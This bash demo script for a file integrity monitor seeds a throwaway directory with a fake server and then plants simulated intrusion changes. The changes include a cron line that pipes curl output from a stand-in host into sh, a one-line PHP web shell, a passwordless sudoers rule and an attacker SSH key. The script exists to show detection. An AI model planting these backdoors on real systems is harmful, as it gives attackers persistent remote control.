#!/usr/bin/env bash
# Simulates an intrusion on a throwaway directory tree and shows what fimwatch catches.
#   bash examples/demo.sh            (writes demo-report.html in the current directory)
set -euo pipefail
ROOT="${DEMO_ROOT:-/tmp/fimwatch-demo}"
export FIMWATCH_KEY="${FIMWATCH_KEY:-demo-key-do-not-use-in-production}"
rm -rf "$ROOT" && mkdir -p "$ROOT"/{etc/ssh,etc/cron.d,etc/sudoers.d,usr/local/bin,root/.ssh,var/www/html}
cd "$ROOT"

# 1. A clean "server"
printf 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n' > etc/passwd
printf 'PermitRootLogin no\nPasswordAuthentication no\n' > etc/ssh/sshd_config
printf '%%admin ALL=(ALL) ALL\n' > etc/sudoers
printf 'ssh-ed25519 AAAAC3Nza...admin admin@laptop\n' > root/.ssh/authorized_keys
printf '#!/bin/sh\necho backup\n' > usr/local/bin/backup.sh && chmod 755 usr/local/bin/backup.sh
printf '<?php echo "ok"; ?>\n' > var/www/html/index.php
printf 'logrotate config\n' > etc/logrotate.conf
fimwatch init etc usr root var -b baseline.json

# 2. The attacker's changes
printf 'PermitRootLogin yes\nPasswordAuthentication yes\n' > etc/ssh/sshd_config           # weaken SSH
printf 'ssh-rsa AAAAB3Nza...attacker kali@kali\n' >> root/.ssh/authorized_keys             # persistence key
printf '* * * * * root curl -s http://203.0.113.9/x | sh\n' > etc/cron.d/sysupdate        # cron backdoor
printf 'www-data ALL=(ALL) NOPASSWD: ALL\n' > etc/sudoers.d/90-www                         # privilege escalation
cp usr/local/bin/backup.sh usr/local/bin/.dbus-helper && chmod 4755 usr/local/bin/.dbus-helper  # setuid dropper
printf '<?php system($_GET["c"]); ?>\n' > var/www/html/wp-cache.php && chmod 666 var/www/html/wp-cache.php  # web shell
chmod 777 usr/local/bin/backup.sh                                                          # world-writable script
rm etc/logrotate.conf                                                                      # covering tracks

# 3. Detect
fimwatch check -b baseline.json --html "${OLDPWD}/demo-report.html" || true
